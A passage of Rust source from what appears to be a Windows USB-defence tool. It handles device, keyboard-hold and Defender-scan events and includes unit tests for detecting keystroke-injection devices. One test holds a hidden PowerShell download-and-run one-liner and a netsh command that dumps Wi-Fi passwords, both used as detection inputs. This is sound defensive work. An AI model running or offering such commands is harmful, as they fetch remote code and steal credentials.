                self.hook_ok = *ok;
                if !ok {
                    self.push_row(
                        &s,
                        RowIcon::Danger,
                        "Keyboard hook failed",
                        format!("SetWindowsHookEx error {err}"),
                        2,
                    );
                }
            }
            Event::WatchRegistered { ok } => self.watch_ok = *ok,
            Event::SelfTest { ok, elevated_fg } => {
                self.selftest = Some((*ok, s.clock[..5].to_string(), *elevated_fg));
                if !ok {
                    let why = if *elevated_fg {
                        "an elevated window is in front (UIPI hides keys from the hook)"
                    } else {
                        "hook did not see the test key; re-installing"
                    };
                    self.push_row(&s, RowIcon::Warn, "Self-test failed", why, 1);
                }
            }
            Event::Iface(i) => {
                // A device that was already connected when the app started was never seen
                // arriving, so its removal carries no root: its own USB-device interface names it.
                let root = i
                    .usb_root
                    .clone()
                    .or_else(|| (i.class == IfaceClass::UsbDevice).then(|| i.instance.clone()));
                if let Some(root) = root {
                    let unplugged = !i.arrival
                        && i.class == IfaceClass::UsbDevice
                        && i.instance.eq_ignore_ascii_case(&root);
                    let up = root.to_uppercase();
                    // Temporary trust ends at unplug, listed or not.
                    if unplugged {
                        self.trusted_session.remove(&up);
                    }
                    if self.hidden.contains(&up) {
                        // Taken off the list by the user: back only after a real unplug.
                        if unplugged {
                            self.hidden.remove(&up);
                        }
                        return;
                    }
                    let clock = s.clock[..5].to_string();
                    let exists = self.device(&root).is_some();
                    if i.arrival && !exists {
                        self.devices.insert(
                            0,
                            DeviceEntry::new(root.clone(), Origin::New, clock.clone(), tick_ms()),
                        );
                        self.selected = Some(root.clone());
                        self.push_row(
                            &s,
                            RowIcon::ArrowIn,
                            "Device connected",
                            format!("{} · {}", vid_pid_of(&root), i.class.label().to_lowercase()),
                            0,
                        );
                    }
                    if let Some(d) = self.device_mut(&root) {
                        if i.arrival {
                            d.present = true;
                            d.gone_at = None;
                            d.gone_tick = None;
                            d.surfaces.insert(IfaceClassKey::of(i.class));
                            if i.class == IfaceClass::Keyboard && i.is_new {
                                d.held_keyboard = true;
                            }
                            d.dirty_since = Some(tick_ms());
                        } else if unplugged {
                            d.present = false;
                            d.identity_changed = None;
                            d.held_keyboard = false;
                            d.gone_at = Some(clock);
                            d.gone_tick = Some(tick_ms());
                        }
                    }
                    if unplugged {
                        self.trusted_session.remove(&up);
                        self.push_row(
                            &s,
                            RowIcon::ArrowOut,
                            "Device disconnected",
                            vid_pid_of(&root),
                            0,
                        );
                    }
                }
            }
            Event::Volume { arrival, letters } => {
                if *arrival {
                    self.push_row(
                        &s,
                        RowIcon::Volume,
                        format!("Drive {letters}: mounted"),
                        "",
                        0,
                    );
                    // Attribute to the most recent new storage device.
                    if let Some(d) = self
                        .devices
                        .iter_mut()
                        .find(|d| d.origin == Origin::New && d.present)
                    {
                        d.letters = letters.clone();
                        d.dirty_since = Some(tick_ms());
                    }
                }
            }
            Event::BlockStart { reason, .. } => {
                self.hold = Some(Hold::new(
                    *reason,
                    s.clock.clone(),
                    s.tick,
                    std::mem::take(&mut self.pending_slipped),
                ));
                // A routine settle hold gets a row only if something was typed (see BlockEnd).
                if reason.is_threat() {
                    self.push_row(&s, RowIcon::Lock, "Keyboard held", reason.label(), 2);
                    self.takeover = true;
                }
            }
            Event::BlockExtended { reason, .. } => {
                if let Some(h) = self.hold.as_mut() {
                    if reason.is_threat() {
                        h.threat = true;
                        h.reason = *reason;
                        self.takeover = true;
                    }
                }
            }
            Event::BlockEnd {
                keys,
                threat,
                released,
            } => {
                if let Some(mut h) = self.hold.take() {
                    h.ended_clock = Some(s.clock.clone());
                    h.released = *released;
                    let human = h.median_gap_ms().map(|m| m >= 60).unwrap_or(true);
                    // Nothing typed and no threat: nothing to report.
                    if *threat || *keys > 0 {
                        let (title, tone) = if *threat {
                            ("Hold ended · threat", 2)
                        } else if human {
                            ("Hold ended · typed by a person", 3)
                        } else {
                            ("Hold ended · machine-speed keys", 2)
                        };
                        // One row; the keys themselves are in LAST HOLD (no toast repeating it).
                        self.push_row(
                            &s,
                            if tone == 2 {
                                RowIcon::Danger
                            } else {
                                RowIcon::Check
                            },
                            title,
                            format!("{keys} keys not delivered"),
                            tone,
                        );
                    }
                    self.last_hold = Some(h);
                }
                self.takeover = false;
                self.unlock_code = None;
            }
            Event::Key(k) => {
                if let Some(h) = self.hold.as_mut() {
                    if h.keys.len() < 20_000 {
                        h.keys.push(*k);
                    }
                }
                // Attribute to held devices (the hook cannot tell keyboards apart).
                if !k.up {
                    for d in self
                        .devices
                        .iter_mut()
                        .filter(|d| d.held_keyboard && d.present)
                    {
                        d.keys_while_held += 1;
                    }
                }
            }
            Event::Burst { rule, ms } => {
                self.push_row(
                    &s,
                    RowIcon::Danger,
                    "Typing rule fired",
                    format!("{} · {ms} ms", rule.label()),
                    2,
                );
                for d in self.devices.iter_mut().filter(|d| {
                    d.origin == Origin::New
                        && d.present
                        && d.surfaces
                            .contains(&IfaceClassKey::of(IfaceClass::Keyboard))
                }) {
                    d.burst = Some((*rule, *ms));
                    d.dirty_since = Some(tick_ms());
                }
                self.takeover = true;
            }
            Event::UnlockCode(c) => self.unlock_code = Some(*c),
            Event::Slipped(keys) => {
                let n = keys.iter().filter(|k| !k.up).count();
                let text = keymap::to_plain(&keymap::decode(keys));
                self.push_row(
                    &s,
                    RowIcon::Danger,
                    format!("{n} keys got through first"),
                    text.replace('\n', " "),
                    2,
                );
                match self.hold.as_mut() {
                    Some(h) => h.slipped.extend(keys.iter().copied()),
                    // The rule fired before its BlockStart reached us: attach to that hold.
                    None => self.pending_slipped.extend(keys.iter().copied()),
                }
            }
            Event::CodeAccepted(_) => {
                self.unlock_code = None;
                self.push_row(&s, RowIcon::Check, "Keyboard allowed with its code", "", 3);
            }
            Event::Pinned { root, .. } => {
                if let Some(d) = self.device_mut(root) {
                    d.identity_changed = None;
                }
            }
            Event::KeyboardsTrusted(ids) => {
                self.trusted_now.extend(ids.iter().cloned());
                for d in self.devices.iter_mut() {
                    d.held_keyboard = false;
                }
            }
            Event::LockWorkstation { why } => {
                self.push_row(&s, RowIcon::Lock, "Workstation locked", *why, 2)
            }
            Event::Alert {
                level,
                class,
                instance,
            } => {
                let (tone, icon) = if *level == AlertLevel::Danger {
                    (2, RowIcon::Danger)
                } else {
                    (1, RowIcon::Warn)
                };
                self.push_row(
                    &s,
                    icon,
                    format!("New {}", class.label().to_lowercase()),
                    vid_pid_of(instance),
                    tone,
                );
            }
            Event::KeyboardGone { instance } => {
                self.push_row(
                    &s,
                    RowIcon::ArrowOut,
                    "Unknown keyboard removed",
                    vid_pid_of(instance),
                    0,
                );
                if self
                    .hold
                    .as_ref()
                    .map(|h| h.reason == BlockReason::NewKeyboard)
                    .unwrap_or(false)
                {
                    self.takeover = false;
                }
            }
            Event::Note(n) => self.notes.push(n.clone()),
            Event::Enumerated {
                usb_root: Some(root),
                ..
            } => {
                if self.hidden.contains(&root.to_uppercase()) {
                    return;
                }
                if self.device(root).is_none() {
                    self.devices.insert(
                        0,
                        DeviceEntry::new(
                            root.clone(),
                            Origin::New,
                            s.clock[..5].to_string(),
                            tick_ms(),
                        ),
                    );
                    self.selected = Some(root.clone());
                    self.push_row(
                        &s,
                        RowIcon::ArrowIn,
                        "Device connected",
                        vid_pid_of(root),
                        0,
                    );
                } else if let Some(d) = self.device_mut(root) {
                    d.present = true;
                    d.gone_at = None;
                    d.dirty_since = Some(tick_ms());
                }
            }
            Event::Enumerated { .. } => {}
            Event::GateResult {
                action,
                ok,
                message,
            } => {
                let (icon, tone) = if *ok {
                    (RowIcon::Check, 3)
                } else {
                    (RowIcon::Warn, 1)
                };
                self.push_row(&s, icon, format!("Gate · {action}"), message.clone(), tone);
                self.gate_busy = false;
                if action == "approve" {
                    if let Some(dev) = self.gate_inflight.take() {
                        self.gate_outcome = Some((dev, *ok, message.clone()));
                    }
                }
                self.gate = crate::gate::state();
                for d in self.devices.iter_mut().filter(|d| d.present) {
                    d.dirty_since = Some(tick_ms());
                }
            }
            Event::IdentityChanged { root, why } => {
                if let Some(d) = self.device_mut(root) {
                    d.identity_changed = Some(why);
                    d.dirty_since = Some(tick_ms());
                }
                self.selected = Some(root.clone());
                self.push_row(&s, RowIcon::Danger, "Not the device you trusted", *why, 2);
            }
            Event::SwitchedOff { root, class } => {
                if let Some(d) = self.device_mut(root) {
                    d.switched_off = true;
                    d.dirty_since = Some(tick_ms());
                }
                self.selected = Some(root.clone());
                self.push_row(
                    &s,
                    RowIcon::Lock,
                    "Device switched off",
                    format!("untrusted {}", class.label().to_lowercase()),
                    2,
                );
            }
            Event::SwitchedOffEnded { root, allowed } => {
                if let Some(d) = self.device_mut(root) {
                    d.switched_off = false;
                    d.dirty_since = Some(tick_ms());
                }
                self.push_row(
                    &s,
                    if *allowed {
                        RowIcon::Check
                    } else {
                        RowIcon::ArrowOut
                    },
                    if *allowed {
                        "Device allowed"
                    } else {
                        "Switched-off device unplugged"
                    },
                    vid_pid_of(root),
                    if *allowed { 3 } else { 0 },
                );
            }
            Event::Capture { root, kind, text } if kind == "PKT" => {
                self.packets_total += 1;
                if let Some(p) = Packet::parse(self.packets_total, root, text) {
                    // Kept: two million packets or 2 GiB of their data, whichever comes first
                    // (a device can send forever; the oldest go first).
                    self.packet_bytes += p.data.len();
                    self.packets.push_back(p);
                    while self.packets.len() > MAX_PACKETS || self.packet_bytes > MAX_PACKET_BYTES {
                        match self.packets.pop_front() {
                            Some(old) => self.packet_bytes -= old.data.len(),
                            None => break,
                        }
                    }
                }
            }
            Event::Capture { root, kind, text } => {
                if let Some(d) = self.device_mut(root) {
                    d.capture
                        .get_or_insert_with(CaptureView::default)
                        .apply_line(kind, text);
                }
                if kind == "DONE" || kind == "ERROR" {
                    let (icon, tone) = if kind == "DONE" {
                        (RowIcon::Check, 3)
                    } else {
                        (RowIcon::Warn, 1)
                    };
                    self.push_row(&s, icon, "Capture ended", clean_text(text, 300), tone);
                }
            }
            Event::ShortcutPassed { combo } => {
                self.push_row(
                    &s,
                    RowIcon::Warn,
                    format!("{combo} reached Windows"),
                    "soon after a USB device arrived",
                    1,
                );
            }
            Event::HookLate { count, max_ms } => {
                self.push_row(
                    &s,
                    RowIcon::Danger,
                    "Keyboard hook ran late",
                    format!("{count} keys, up to {max_ms} ms late"),
                    2,
                );
            }
            Event::CodeExhausted => {}
            Event::RunSelfTest | Event::ShowWindow | Event::Tray(_) | Event::Quit => {}
        }
    }
}

#[cfg(test)]
mod probe_tests {
    use super::*;

    #[test]
    fn probes_and_typing_rhythm_reach_the_verdict() {
        let mut c = CaptureView::default();
        c.apply_line(
            "PROBE",
            "desc\tchanged\tdevice descriptor bytes 8-11 differ between reads",
        );
        c.apply_line(
            "PROBE",
            "strings\thidden\tindex 0x23 (LANGID 0409): \"Hak5 Bash Bunny\"",
        );
        c.apply_line(
            "PROBE",
            "led\treacted\tstarted typing 420 ms after Caps Lock turned on",
        );
        c.apply_line(
            "PROBE",
            "net\topen-ports\t22 (SSH), 1471 (WiFi Pineapple UI)",
        );
        c.apply_line(
            "PROBE",
            "twice\tsame\tunit 0: 12 ranges read twice, identical",
        );
        // An injector: keys held 8 ms, 20 ms apart with almost no variation.
        c.apply_line("KEYSTATS", "40\t8000\t500\t20000\t30\t100\t60");
        for _ in 0..40 {
            c.apply_line("KEY", "a");
        }
        // A flood of hidden strings can't push out what came after it.
        for i in 0..500 {
            c.apply_line("PROBE", &format!("strings\thidden\tindex {i}"));
        }
        c.apply_line("PROBE", "twice\tchanged\tunit 0: LBA 0 changed");
        let s = c.seen();
        assert!(s.read_twice.is_some());
        assert!(s.desc_changed.is_some() && s.led_reacted.is_some() && s.open_ports.is_some());
        assert_eq!(s.hidden_strings.len(), 64);
        let mut m = CaptureView::default();
        m.apply_line(
            "PROBE",
            "strings\thidden\tindex 0xEE (LANGID 0409): \"MSFT100\u{1}\"",
        );
        assert!(
            m.seen().hidden_strings.is_empty(),
            "Microsoft's OS string is not hidden"
        );
        assert!(
            s.machine_rhythm.is_some()
                && s.shift_together == Some(100)
                && s.first_key_ms == Some(60)
        );
        let base = crate::device::risk::Risk::default();
        let r = crate::device::risk::with_seen(&base, &s);
        assert_eq!(r.level, crate::device::risk::Level::Danger);
        assert!(r.reasons.iter().any(|x| x.text.contains("Hak5")));

        // A person: holds vary, pace varies.
        let mut h = CaptureView::default();
        h.apply_line("KEYSTATS", "40\t95000\t40000\t180000\t450\t5\t9000");
        assert!(h.seen().machine_rhythm.is_none());
        // A YubiKey's one-time code is machine-made on purpose.
        let mut y = CaptureView::default();
        y.apply_line("KEYSTATS", "45\t8000\t300\t9000\t20\t0\t40");
        for ch in "ccccccbdefghijklnrtuvcbdefghijklnrtuvcbdefghi".chars() {
            y.apply_line("KEY", &ch.to_string());
        }
        y.apply_line("KEY", "ENTER");
        let ys = y.seen();
        assert!(
            ys.machine_rhythm.is_none() && ys.first_key_ms.is_none(),
            "{ys:?}"
        );
    }
}

#[cfg(test)]
mod payload_tests {
    #[test]
    fn typed_payloads_and_implant_networks_are_named() {
        let p = super::payload_signs(
            "powershell -w hidden -nop iex(iwr https://x.invalid/y.ps1 -useb)",
        );
        assert!(
            p.contains(&"hidden PowerShell") && p.contains(&"download and run"),
            "{p:?}"
        );
        assert!(
            super::payload_signs("netsh wlan show profile * key=clear")
                .contains(&"credential theft")
        );
        assert!(super::payload_signs("notepad").is_empty());
        assert!(
            super::payload_signs("index.html").is_empty(),
            "iex only as a word"
        );
        assert!(super::implant_pool("10.0.0.2 from 172.16.64.1").is_some());
        assert!(super::implant_pool("192.168.1.20 from 192.168.1.1").is_none());
    }
}

#[cfg(test)]
mod claim_tests {
    #[test]
    fn sizes_in_names_are_read() {
        assert_eq!(super::claimed_bytes("Ultra 64GB"), Some(64_000_000_000));
        assert_eq!(super::claimed_bytes("Disk 1 TB"), Some(1_000_000_000_000));
        assert_eq!(super::claimed_bytes("2T Flash"), Some(2_000_000_000_000));
        assert_eq!(super::claimed_bytes("Flash Disk"), None);
        assert_eq!(super::claimed_bytes("USB3.0 128GB"), Some(128_000_000_000));
        assert_eq!(super::claimed_bytes("GB64"), None);
    }
}

#[cfg(test)]
mod capture_tests {
    use super::*;

    fn view(lines: &[(&str, &str)]) -> CaptureView {
        let mut c = CaptureView::default();
        for (k, t) in lines {
            c.apply_line(k, t);
        }
        c
    }

    fn file(unit: u16, path: &str) -> String {
        format!("{unit}\t0\t{path}\tfalse\t10\tfalse\tfalse\t\t\t\t\t\tfalse")
    }

    /// Two mass-storage interfaces each have a LUN 0: interface 1's clean unit must not replace
    /// interface 0's failing one, nor its AVOK clear interface 0's file of the same name.
    #[test]
    fn keystroke_gaps_are_told_by_their_fixed_start_only() {
        assert!(super::keystroke_gap(
            "keystrokes not decodable: report id 3, 9 bytes (interface 0)"
        ));
        assert!(super::keystroke_gap("suspicious rollover: interface 1"));
        assert!(super::keystroke_gap(
            "interface 0 pipe 81 reader stopped unexpectedly (error 31)"
        ));
        // Device text later in a storage line can't move it into the keystroke bucket.
        assert!(!super::keystroke_gap(
            "unit 0: listing cut short: keystrokes stopped unexpectedly reader"
        ));
        assert!(!super::keystroke_gap(
            "storage (interface 0) reader stopped unexpectedly"
        ));
        assert!(!super::keystroke_gap("interface x pipe 81 reader"));
    }

    #[test]
    fn units_on_two_interfaces_do_not_collide() {
        let a = 0u16; // interface 0, LUN 0
        let b = crate::gate::msc::unit_id(1, 0);
        let c = view(&[
            (
                "DISK",
                &format!("{a}\tEvil\tA\t1\t0\t512\t0\ttrue\tnot ready (no medium)"),
            ),
            ("INCOMPLETE", "unit 0: not read: not ready"),
            ("DISK", &format!("{b}\tNice\tB\t1\t100\t512\t0\ttrue\t")),
            ("FILE", &file(a, "\\run.exe")),
            ("FILE", &file(b, "\\run.exe")),
            ("AVOK", &format!("{b}\t0\t\\run.exe")),
            ("AVDONE", &format!("{b}\t1\t0\tcomplete\ttrue\t1\t1\t0\t")),
        ]);
        assert_eq!(c.disks.len(), 2);
        assert_eq!(c.disks[0].error, "not ready (no medium)");
        assert!(c.listing_incomplete());
        assert!(c.av_ok.contains(&(b, 0, "\\run.exe".into())));
        assert!(!c.av_ok.contains(&(a, 0, "\\run.exe".into())));
        assert_eq!(c.av_verdict(b), AvVerdict::Clean(1));
        // Unit 0 was never scanned: said so, by its own name.
        assert!(matches!(c.av_verdict(a), AvVerdict::NotScanned(_)));
        assert_eq!(unit_label(b), "unit 1:0");
    }

    #[test]
    fn a_unit_reported_twice_keeps_its_error() {
        let c = view(&[
            ("DISK", "0\tA\tB\t1\t0\t512\t0\ttrue\tread failed"),
            ("DISK", "0\tA\tB\t1\t100\t512\t0\ttrue\t"),
        ]);
        assert_eq!(c.disks.len(), 1);
        assert_eq!(c.disks[0].error, "read failed");
        assert!(c.incomplete);
    }

    #[test]
    fn nothing_found_only_when_every_file_was_scanned() {
        let base = [
            ("DISK", "0\tA\tB\t1\t100\t512\t0\ttrue\t"),
            (
                "FILE",
                "0\t0\t\\a.txt\tfalse\t1\tfalse\tfalse\t\t\t\t\t\tfalse",
            ),
            (
                "FILE",
                "0\t0\t\\b.exe\tfalse\t1\tfalse\tfalse\t\t\t\t\t\tfalse",
            ),
            (
                "FILE",
                "0\t0\t\\dir\ttrue\t0\tfalse\tfalse\t\t\t\t\t\tfalse",
            ),
            (
                "FILE",
                "0\t0\t\\gone.exe\tfalse\t1\tfalse\tfalse\t\t\t\t\t\ttrue",
            ),
            ("AVOK", "0\t0\t\\a.txt"),
        ];
        // The scan ran, but \b.exe has no AVOK: not "nothing found".
        let mut c = view(&base);
        c.apply_line("AVDONE", "0\t2\t0\tcomplete\ttrue\t2\t2\t0\t");
        assert_eq!(
            c.av_verdict(0),
            AvVerdict::Partly {
                ok: 1,
                unscanned: 1
            }
        );
        assert!(c.av_verdict(0).text(0).contains("1 not scanned"));
        // Both scanned: nothing found (directories and deleted entries don't count).
        c.apply_line("AVOK", "0\t0\t\\b.exe");
        assert_eq!(c.av_verdict(0), AvVerdict::Clean(2));
        assert!(c.av_verdict(0).text(0).contains("nothing found"));
        // The same, but the scan did not run (MpCmdRun failed): never "nothing found".
        let mut c = view(&base);
        c.apply_line("AVOK", "0\t0\t\\b.exe");
        c.apply_line(
            "AVDONE",
            "0\t2\t0\tcomplete\tfalse\t2\t2\t0\tMpCmdRun failed: hr = 0x800106BA",
        );
        let v = c.av_verdict(0);
        assert_eq!(
            v.text(0),
            "Defender did not scan unit 0 (MpCmdRun failed: hr = 0x800106BA)"
        );
        // An AVDONE from before the `ran` field: not a scan either.
        let mut c = view(&base);
        c.apply_line("AVOK", "0\t0\t\\b.exe");
        c.apply_line("AVDONE", "0\t2\t0\tcomplete");
        assert!(matches!(c.av_verdict(0), AvVerdict::NotScanned(_)));
        // Ran, every listed file has an AVOK, but the extraction was partial.
        let mut c = view(&base);
        c.apply_line("AVOK", "0\t0\t\\b.exe");
        c.apply_line("AVDONE", "0\t2\t0\tpartial\ttrue\t3\t2\t1\t");
        assert_eq!(
            c.av_verdict(0),
            AvVerdict::Partly {
                ok: 2,
                unscanned: 1
            }
        );
    }

    #[test]
    fn every_listed_unit_gets_a_defender_line() {
        let mut c = CaptureView::with_defender_scan();
        for (k, t) in [
            ("DISK", "0\tA\tB\t1\t100\t512\t0\ttrue\t"),
            ("DISK", "1\tA\tCD\t1\t100\t2048\t5\ttrue\t"),
            ("DISK", "2\tA\tC\t1\t100\t512\t0\ttrue\t"),
            ("AVSKIP", "1\tCD contents are not copied out for scanning"),
            (
                "AVDONE",
                "0\t0\t0\tcomplete\tfalse\t0\t0\t0\tno files to scan",
            ),
            ("END", ""),
        ] {
            c.apply_line(k, t);
        }
        let lines: Vec<String> = c.av_units().iter().map(|(u, v)| v.text(*u)).collect();
        assert_eq!(
            lines,
            vec![
                "Defender did not scan unit 0 (no files to scan)",
                "Defender did not scan unit 1 (CD contents are not copied out for scanning)",
                "Defender did not scan unit 2 (no result came back)",
            ]
        );
        // Without a scan asked for, nothing is said.
        let c = view(&[("DISK", "0\tA\tB\t1\t100\t512\t0\ttrue\t")]);
        assert!(c.av_units().is_empty());
    }

    #[test]
    fn detections_win_over_everything() {
        let c = view(&[
            ("DISK", "0\tA\tB\t1\t100\t512\t0\ttrue\t"),
            ("AV", "0\t0\t\\x.exe\tTrojan:Win32/Test"),
            (
                "AVDONE",
                "0\t1\t1\tcomplete\tfalse\t1\t0\t0\tstopped during the scan",
            ),
        ]);
        assert_eq!(c.av_verdict(0), AvVerdict::Found(1));
    }

    /// A unit whose listing is not whole is never "nothing found", even when every file that
    /// was listed has an AVOK; another unit's gap does not spoil it.
    #[test]
    fn clean_needs_a_whole_listing() {
        let base = [
            ("DISK", "0\tA\tB\t1\t100\t512\t0\ttrue\t"),
            ("DISK", "1\tA\tC\t1\t100\t512\t0\ttrue\t"),
            (
                "FILE",
                "0\t0\t\\a.txt\tfalse\t1\tfalse\tfalse\t\t\t\t\t\tfalse",
            ),
            ("AVOK", "0\t0\t\\a.txt"),
            ("AVDONE", "0\t1\t0\tcomplete\ttrue\t1\t1\t0\t"),
        ];
        assert_eq!(view(&base).av_verdict(0), AvVerdict::Clean(1));
        let long = file(0, &format!("\\{}", "p".repeat(MAX_PATH_BYTES)));
        let cases: [(&str, &str); 7] = [
            (
                "INCOMPLETE",
                "unit 0: listing cut short: the read budget ran out",
            ),
            ("NOTE", "unit 0: incomplete: folder \\x not read"),
            ("INCOMPLETE", "something was cut short somewhere"),
            ("FILE", "not a file line"),
            ("FILE", &long),
            ("DROPPED", "0\t1"),
            ("AV", "garbage"),
        ];
        for (k, t) in cases {
            let mut c = view(&base);
            c.apply_line(k, t);
            assert!(
                matches!(c.av_verdict(0), AvVerdict::Partly { .. }),
                "{k} {t:.60}: {:?}",
                c.av_verdict(0)
            );
        }
        // A read error on the unit itself.
        let mut c = view(&base);
        c.apply_line(
            "DISK",
            "0\tA\tB\t1\t100\t512\t0\ttrue\tREAD at 5: command failed",
        );
        assert!(matches!(c.av_verdict(0), AvVerdict::Partly { .. }));
        // Volumes past the cap.
        let mut c = view(&base);
        c.not_kept = 1;
        assert!(matches!(c.av_verdict(0), AvVerdict::Partly { .. }));
        // Unit 1 (interface 0) or unit 1:0 being incomplete says nothing about unit 0.
        for other in [
            "unit 1: listing cut short: x",
            "unit 1:0: CD listing cut short: UDF tree not listed",
        ] {
            let mut c = view(&base);
            c.apply_line("INCOMPLETE", other);
            assert!(c.listing_incomplete());
            assert_eq!(c.av_verdict(0), AvVerdict::Clean(1), "{other}");
        }
        assert_eq!(unit_of_note("unit 1:0: x"), Some(256));
        assert_eq!(unit_of_note("unit 3: x"), Some(3));
        assert_eq!(
            unit_of_note("unit 3 and the units after it: not read"),
            Some(3)
        );
        assert_eq!(unit_of_note("units: x"), None);
        assert_eq!(unit_of_note("unit 99999: x"), None);
    }

    /// The kept detection list is capped; the count is not.
    #[test]
    fn detections_past_the_cap_still_count() {
        let mut c = view(&[("DISK", "0\tA\tB\t1\t100\t512\t0\ttrue\t")]);
        for i in 0..(MAX_AV + 5) {
            c.apply_line("AV", &format!("0\t0\t\\f{i}.exe\tTrojan:Win32/Test"));
        }
        assert_eq!(c.av.len(), MAX_AV);
        assert_eq!(c.av_verdict(0), AvVerdict::Found(MAX_AV + 5));
        // A unit whose detections were all lost on the way, but whose AVDONE counted them.
        let c = view(&[
            ("DISK", "1\tA\tB\t1\t100\t512\t0\ttrue\t"),
            (
                "FILE",
                "1\t0\t\\a.txt\tfalse\t1\tfalse\tfalse\t\t\t\t\t\tfalse",
            ),
            ("AVOK", "1\t0\t\\a.txt"),
            ("AVDONE", "1\t2\t3\tcomplete\ttrue\t1\t1\t0\t"),
        ]);
        assert_eq!(c.av_verdict(1), AvVerdict::Found(3));
        // Another unit's detections dropped past the cap: no unit is called clean.
        let mut c = view(&[
            ("DISK", "0\tA\tB\t1\t100\t512\t0\ttrue\t"),
            (
                "FILE",
                "0\t0\t\\a.txt\tfalse\t1\tfalse\tfalse\t\t\t\t\t\tfalse",
            ),
            ("AVOK", "0\t0\t\\a.txt"),
            ("AVDONE", "0\t1\t0\tcomplete\ttrue\t1\t1\t0\t"),
        ]);
        assert_eq!(c.av_verdict(0), AvVerdict::Clean(1));
        c.av_dropped = 1;
        assert!(matches!(c.av_verdict(0), AvVerdict::Partly { .. }));
    }

    #[test]
    fn device_strings_are_cleaned_when_parsed() {
        let c = view(&[
            (
                "DISK",
                "0\tEvil\u{202E}rodneV\tStick\u{0007}\t1\t1\t512\t0\ttrue\t",
            ),
            (
                "VOL",
                "0\t0\tMBR\t0x0C\tFAT32\t0\t1\tLA\u{2067}BEL\tfalse\tpart\u{200B}name",
            ),
            ("VMETA", "0\t0\tOEM\u{202E}\tMS\u{0000}WIN"),
            ("AV", "0\t0\t\\x.exe\tTrojan\u{202E}:exe"),
            ("STATUS", "VM: \u{202E}gnihton"),
            ("NOTE", "unit 0: \u{1B}[2Jcleared"),
            ("KEY", "\u{202E}"),
            ("KEY", "a"),
        ]);
        let all = [
            c.disks[0].vendor.as_str(),
            &c.disks[0].product,
            &c.volumes[0].label,
            &c.volumes[0].part_name,
            &c.volumes[0].meta[0].0,
            &c.volumes[0].meta[0].1,
            &c.av[0].3,
            &c.status,
            &c.disk_notes[0],
            &c.typed,
        ];
        for s in all {
            assert!(!s.chars().any(hidden_char), "{s:?}");
        }
        assert_eq!(c.typed, "[U+202E]a");
        // Paths stay as stored: they are what Defender's lines refer to.
        assert_eq!(c.av[0].2, "\\x.exe");
    }

    #[test]
    fn what_is_kept_is_capped_and_drops_are_counted() {
        let mut c = CaptureView::default();
        for i in 0..(MAX_VOLUMES + 5) {
            c.apply_line("VOL", &format!("0\t{i}\tMBR\tt\tFAT\t0\t1\t\tfalse\t"));
        }
        assert_eq!(c.volumes.len(), MAX_VOLUMES);
        assert_eq!(c.not_kept, 5);
        assert!(c.listing_incomplete());
        let mut c = CaptureView::default();
        for i in 0..(MAX_GAPS + 1) {
            c.apply_line("GAP", &format!("0\t{i}\t1\tunallocated\tfalse\t0"));
        }
        assert_eq!(c.gaps.len(), MAX_GAPS);
        assert!(c.listing_incomplete());
        // Notes: capped, but an INCOMPLETE always sets the flag.
        let mut c = CaptureView::default();
        for _ in 0..(3 * MAX_DISK_NOTES) {
            c.apply_line("NOTE", &"x".repeat(5000));
        }
        assert_eq!(c.disk_notes.len(), MAX_DISK_NOTES);
        assert!(c.disk_notes[0].chars().count() <= MAX_NOTE_CHARS + 1);
        assert!(!c.incomplete);
        for _ in 0..(3 * MAX_DISK_NOTES) {
            c.apply_line("INCOMPLETE", "unit 0: cut");
        }
        assert!(c.incomplete);
        assert_eq!(c.disk_notes.len(), 2 * MAX_DISK_NOTES);
        assert!(c.notes_dropped > 0);
        // Network: lines, line length and signals capped; the verdict's signals always kept.
        let mut c = CaptureView::default();
        for i in 0..200 {
            c.apply_line("NET", &format!("udp\t{}\tjunk-{i}", "s".repeat(10_000)));
        }
        c.apply_line("NET", "udp\tx\troute-hijack");
        assert!(c.net_flags.len() <= MAX_NET_FLAGS + VERDICT_NET_FLAGS.len());
        assert!(c.net_flags.contains("route-hijack"));
        assert!(c.net.iter().all(|l| l.chars().count() < MAX_NET_CHARS + 64));
        // Serial output stays within its cap.
        let mut c = CaptureView::default();
        for _ in 0..10 {
            c.apply_line("SERIAL", &"y".repeat(60_000));
        }
        assert!(c.serial.len() <= MAX_SERIAL_BYTES + 8);
        // Over-long paths are counted, not kept.
        let mut c = CaptureView::default();
        c.apply_line(
            "FILE",
            &file(0, &format!("\\{}", "p".repeat(MAX_PATH_BYTES))),
        );
        assert_eq!(c.files_dropped, 1);
        assert!(c.listing_incomplete());
        // Lines the reader could not hand over.
        let mut c = CaptureView::default();
        c.apply_line("DROPPED", "10\t0");
        assert_eq!(c.pkts_dropped, 10);
        assert!(!c.listing_incomplete());
        c.apply_line("DROPPED", "0\t2");
        assert!(c.listing_incomplete());
    }

    #[test]
    fn packet_data_is_capped() {
        let hex = "AB".repeat(100_000);
        let p = Packet::parse(1, "dev", &format!("5\tin\t81\tbulk\t08\t-\t100000\t{hex}")).unwrap();
        assert_eq!(p.data.len(), MAX_PACKET_DATA);
        assert_eq!(p.len, 100_000);
        // A multi-byte character at the cut does not break it.
        let odd = format!("{}é{}", "A".repeat(MAX_PACKET_DATA * 2 - 1), "B".repeat(10));
        assert!(Packet::parse(2, "dev", &format!("5\tin\t81\tbulk\t08\t-\t1\t{odd}")).is_some());
    }
}
